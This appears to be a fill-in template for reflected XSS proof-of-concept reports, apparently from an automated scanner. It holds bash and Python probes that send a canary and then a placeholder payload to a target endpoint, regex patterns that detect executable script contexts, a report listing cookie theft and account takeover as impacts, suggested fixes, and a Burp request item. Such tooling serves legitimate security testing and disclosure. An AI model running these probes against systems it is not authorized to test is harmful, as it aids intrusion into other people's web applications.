---
type: xss
---

# XSS PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
CANARY="{CANARY}"
PAYLOAD='{PAYLOAD}'

echo "=== Step 1: Baseline ==="
curl -sS "${TARGET}{ENDPOINT}?q=hello" -o /tmp/xss_baseline.html
echo "[baseline] saved to /tmp/xss_baseline.html"

echo "=== Step 2: Canary reflection test ==="
curl -sS "${TARGET}{ENDPOINT}?q=${CANARY}" -o /tmp/xss_canary.html
if grep -q "${CANARY}" /tmp/xss_canary.html; then
  echo "[canary] reflected in response"
else
  echo "[canary] NOT reflected — XSS unlikely"
  exit 1
fi

echo "=== Step 3: Payload execution test ==="
ENC_PAYLOAD=$(python3 -c "import urllib.parse,sys; print(urllib.parse.quote(sys.argv[1]))" "${PAYLOAD}")
curl -sS "${TARGET}{ENDPOINT}?q=${ENC_PAYLOAD}" -o /tmp/xss_payload.html
if grep -q "${PAYLOAD}" /tmp/xss_payload.html && ! grep -q "&lt;" /tmp/xss_payload.html; then
  echo "[VULNERABLE] Payload reflected without sanitization"
  echo "Open /tmp/xss_payload.html in a browser to confirm execution"
else
  echo "[SANITIZED] Payload is HTML-encoded or filtered"
  exit 1
fi
```

## poc.py

```python
#!/usr/bin/env python3
"""
{TITLE}
Generated: {TIMESTAMP}

XSS on {ENDPOINT}?q={PAYLOAD}
"""
import re
import sys
import urllib.parse

import requests

TARGET = "https://{TARGET_HOST}"
CANARY = "{CANARY}"
PAYLOAD = """{PAYLOAD}"""


def main() -> int:
    # Canary reflection
    r_canary = requests.get(f"{TARGET}{ENDPOINT}", params={"q": CANARY}, timeout=10)
    if CANARY not in r_canary.text:
        print(f"[canary] not reflected; XSS not applicable")
        return 1
    print(f"[canary] reflected ({len(re.findall(CANARY, r_canary.text))} occurrences)")

    # Payload execution
    r_payload = requests.get(f"{TARGET}{ENDPOINT}", params={"q": PAYLOAD}, timeout=10)

    # Check executable context
    executable_patterns = [
        rf"<script[^>]*>[^<]*{re.escape(CANARY)}",
        rf"on[a-z]+\s*=\s*['\"][^'\"]*{re.escape(CANARY)}",
        rf"<(svg|iframe|img|input)[^>]*{re.escape(CANARY)}",
        rf"href\s*=\s*['\"]?javascript:[^'\"]*{re.escape(CANARY)}",
    ]
    entities_present = any(e in r_payload.text for e in ["&lt;", "&gt;", "&quot;"])
    exec_match = any(re.search(p, r_payload.text, re.IGNORECASE) for p in executable_patterns)

    if exec_match and not entities_present:
        print("[VULNERABLE] Payload appears in executable context without HTML-entity escaping")
        print(f"   Payload: {PAYLOAD}")
        return 0
    elif entities_present:
        print("[SANITIZED] Payload appears HTML-entity escaped")
        return 1
    else:
        print("[NO_EXEC_CONTEXT] Payload reflected but not in executable context")
        return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Reflected XSS
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}`
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `q` parameter at `{ENDPOINT}` reflects user input into the HTML response without
sufficient sanitization. A payload in the form `{PAYLOAD}` is rendered in an executable
context (between HTML tags or within a JavaScript attribute), allowing an attacker to
run arbitrary JavaScript in a victim's browser.

## Reproduction

### Prerequisites
- `curl` and optionally `python3 + requests`
- A modern browser

### Canary verification
```
curl "https://{TARGET_HOST}{ENDPOINT}?q={CANARY}"
# Expected: response body contains "{CANARY}" (reflection confirmed)
```

### Payload execution
Open the following URL in a browser:
```
https://{TARGET_HOST}{ENDPOINT}?q={URL_ENCODED_PAYLOAD}
```

The payload `{PAYLOAD}` will execute in the browser's JS context.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Session hijacking**: exfiltrate `document.cookie` (if `HttpOnly` is not set)
- **Credential theft**: phishing form overlay targeting logged-in users
- **Account takeover chain**: combine with CSRF-susceptible endpoints

## Suggested Fix

1. HTML-escape all user input before rendering (context-aware encoding)
2. Enforce a strict Content-Security-Policy with `script-src 'self'` (no `unsafe-inline`)
3. Set `X-Content-Type-Options: nosniff`
4. For JSON APIs, return `Content-Type: application/json` (not `text/html`)
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}?q={URL_ENCODED_PAYLOAD}</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>GET</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[GET {ENDPOINT}?q={URL_ENCODED_PAYLOAD} HTTP/1.1
Host: {TARGET_HOST}
Accept: text/html

]]></request>
    <comment>XSS — canary + payload in executable context</comment>
  </item>
</items>
```
